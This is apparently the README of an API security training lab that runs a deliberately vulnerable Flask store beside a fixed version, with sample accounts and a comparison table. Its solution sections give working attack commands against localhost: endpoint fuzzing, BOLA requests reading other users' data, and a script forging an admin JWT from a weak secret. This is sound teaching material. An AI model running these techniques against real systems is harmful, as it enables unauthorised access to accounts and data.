<div align="center">

# ShopEasy

**Break an online store's API, then attack the fixed version and see what changed.**

A free, hands-on API security lab for beginners. Two copies of the same store run side by side:<br>one vulnerable on purpose, one with those holes closed.

[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![OWASP API Top 10](https://img.shields.io/badge/OWASP-API%20Top%2010%202023-black?logo=owasp)](https://owasp.org/API-Security/editions/2023/en/0x11-t10/)
[![Python 3.11](https://img.shields.io/badge/python-3.11-3776AB?logo=python&logoColor=white)](https://www.python.org/)
[![Docker Compose](https://img.shields.io/badge/docker-compose-2496ED?logo=docker&logoColor=white)](#quick-start)

[Quick start](#quick-start) · [The attacks](#the-attacks) · [Vulnerable vs fixed](#vulnerable-vs-fixed) · [Step-by-step guide](https://sarathg.me/shopeasy.html)

</div>

| Vulnerable store, port 5000 | Fixed store, port 5001 |
|:---:|:---:|
| ![Vulnerable store home page with orange branding](docs/images/vulnerable.png) | ![Fixed store home page with green branding and a secure version banner](docs/images/secure.png) |

> [!WARNING]
> The vulnerable store is insecure by design and runs Flask in debug mode. Run it only on a machine and network you trust, never on a public server. Docker publishes ports 5000 and 5001 on all network interfaces, so other devices on your network may be able to reach them.

## Why this lab

- **Compare, don't just exploit.** Run the same request against both stores and see how the response changes.
- **Read the fix.** Each app is one short Python file, so you can put the vulnerable and fixed code next to each other.
- **Small enough to finish.** Four attacks, sample accounts and data included, no sign-up and no cloud.

## Quick start

You need [Docker](https://docs.docker.com/get-started/get-docker/) with Docker Compose.

```bash
git clone https://github.com/secretguard/shopeasy.git
cd shopeasy/shopeasy
docker compose up --build -d
```

| Store | Address |
|---|---|
| Vulnerable | http://localhost:5000 |
| Fixed | http://localhost:5001 |

Sign in to either store with one of these accounts:

| Username | Password | User ID | Role |
|---|---|:---:|---|
| `alice` | `alice123` | 1 | user (start here) |
| `bob` | `bob456` | 2 | user |
| `charlie` | `charlie789` | 3 | user |
| `admin` | `adminpass` | 4 | admin |

To stop the lab and reset its data, run `docker compose down`.

<details>
<summary><b>Run only one store, or run without Docker</b></summary>

<br>

To run one store with Docker, start it from its own folder:

```bash
cd shopeasy-vulnerable   # or shopeasy-secure
docker compose up --build -d
```

To run one without Docker, use a virtual environment:

```bash
cd shopeasy-vulnerable   # or shopeasy-secure
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
python app.py
```

</details>

## The attacks

Try each goal yourself before you open the solution. You need `curl` and Python 3, plus [ffuf](https://github.com/ffuf/ffuf) for the first attack. On Windows, run the commands in WSL or Git Bash.

| # | Goal | Weakness | OWASP API 2023 |
|:---:|---|---|---|
| 1 | Find endpoints the store never mentions | Debug and admin routes left open | [API8](https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/), [API5](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/) |
| 2 | Read Bob's order while signed in as Alice | No ownership check (BOLA) | [API1](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/) |
| 3 | Read the admin's private messages | User ID taken from the request (BOLA) | [API1](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/) |
| 4 | Turn Alice into an admin and capture the flag | Weak JWT secret, role trusted from the token | [API2](https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/) |

First, sign in as Alice and keep the token. The solutions below use it.

```bash
TOKEN=$(curl -s http://localhost:5000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' \
  | python3 -c "import sys, json; print(json.load(sys.stdin)['token'])")
```

<details>
<summary><b>Solution 1: find hidden endpoints</b></summary>

<br>

Run this from the top folder of the repository, where `api-wordlist.txt` is:

```bash
ffuf -ic -u http://localhost:5000/api/FUZZ -w api-wordlist.txt -mc 200
```

Then look at what it found. Neither request needs a login:

```bash
curl -s http://localhost:5000/api/debug/config   # leaks the JWT secret
curl -s http://localhost:5000/api/admin/users    # leaks every password
```

</details>

<details>
<summary><b>Solution 2: read another customer's order</b></summary>

<br>

Order 3 belongs to Bob. The API checks that you are signed in, but not that the order is yours.

```bash
curl -s http://localhost:5000/api/orders/3 -H "Authorization: Bearer $TOKEN"
```

</details>

<details>
<summary><b>Solution 3: read the admin's messages</b></summary>

<br>

The API trusts the `user_id` in the address instead of the one in your token.

```bash
curl -s "http://localhost:5000/api/messages?user_id=4" -H "Authorization: Bearer $TOKEN"
```

</details>

<details>
<summary><b>Solution 4: forge an admin token</b></summary>

<br>

Attack 1 leaked the signing secret, `secret123`. It is also weak enough to guess with a wordlist. Use it to sign a token that says Alice is an admin:

```bash
FORGED=$(python3 - <<'PY'
import base64, hashlib, hmac, json

def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
payload = b64(json.dumps({"user_id": 1, "username": "alice", "role": "admin"}).encode())
signature = b64(hmac.new(b"secret123", f"{header}.{payload}".encode(), hashlib.sha256).digest())
print(f"{header}.{payload}.{signature}")
PY
)
curl -s http://localhost:5000/api/admin/secret -H "Authorization: Bearer $FORGED"
```

</details>

**Now repeat all four on port 5001.** Sign in there for a new token, because each store signs its own.

For a slower walkthrough with explanations and expected output, follow the [step-by-step guide](https://sarathg.me/shopeasy.html).

## Vulnerable vs fixed

| Request | Vulnerable (5000) | Fixed (5001) | What changed |
|---|---|---|---|
| `GET /api/debug/config` | `200`, leaks the JWT secret | `404` | Endpoint removed |
| `GET /api/admin/users`, no login | `200`, with passwords | `401` | Login and admin role required, passwords never returned |
| `GET /api/orders/3` as Alice | `200`, Bob's order | `403` | Order must belong to the signed-in user |
| `GET /api/messages?user_id=4` as Alice | `200`, the admin's inbox | `200`, Alice's own inbox | User ID comes from the token only |
| `GET /api/admin/secret`, token forged with `secret123` | `200`, flag captured | `401` | Different secret, and the role is read from the database |
| Many login attempts | Never blocked | `429` after 10 a minute | Login rate limit |

To see the fixes in code, compare the two files from the `shopeasy` folder:

```bash
diff -y -W 200 shopeasy-vulnerable/app.py shopeasy-secure/app.py | less
```

> [!NOTE]
> "Fixed" means the attacks above no longer work. It is teaching code, not a template for a real store. For example, the Compose files contain a placeholder `JWT_SECRET` that anyone can read here, and someone who knows it can sign a token for the admin's user ID. Passwords use a fast hash with a shared salt, where a real app should use Argon2 or bcrypt. Spotting why these matter is a good extra exercise.

## What's inside

```text
.
├── api-wordlist.txt            Wordlist for attack 1
└── shopeasy/
    ├── docker-compose.yml      Starts both stores
    ├── shopeasy-vulnerable/    Flask app on port 5000
    └── shopeasy-secure/        Flask app on port 5001
```

Both stores use Flask, PyJWT and SQLite.

## Troubleshooting

| Problem | Fix |
|---|---|
| Port 5000 is already in use on a Mac | AirPlay Receiver uses it. Turn it off in System Settings, or change `"5000:5000"` to `"5050:5000"` in `docker-compose.yml` and use port 5050. |
| `Cannot connect to the Docker daemon` | Start Docker Desktop, or run `sudo systemctl start docker` on Linux. |
| `Too many login attempts` on port 5001 | That is the rate limit working. Wait a minute. |
| `Invalid or expired token` | Tokens last 24 hours and work only on the store that issued them. Sign in again. |

## Contributing

Found a bug, or a step that confused you? [Open an issue](https://github.com/secretguard/shopeasy/issues). Fixes and new attack ideas are welcome as pull requests. If you add a weakness to the vulnerable store, please add its fix to the other one.

## Responsible use

Use these techniques only on this lab, or on systems you have written permission to test.

## Author and licence

Built by [Sarath G](https://sarathg.me) for anyone who wants to start learning API security. If you want feedback on your findings, see [an example of a reviewed finding](https://sarathg.me/sample-review/), or [learn with Sarath one to one](https://folio.sarathg.me/).

Released under the [MIT License](LICENSE). Icon credits are in [THIRD-PARTY-NOTICES.md](THIRD-PARTY-NOTICES.md).
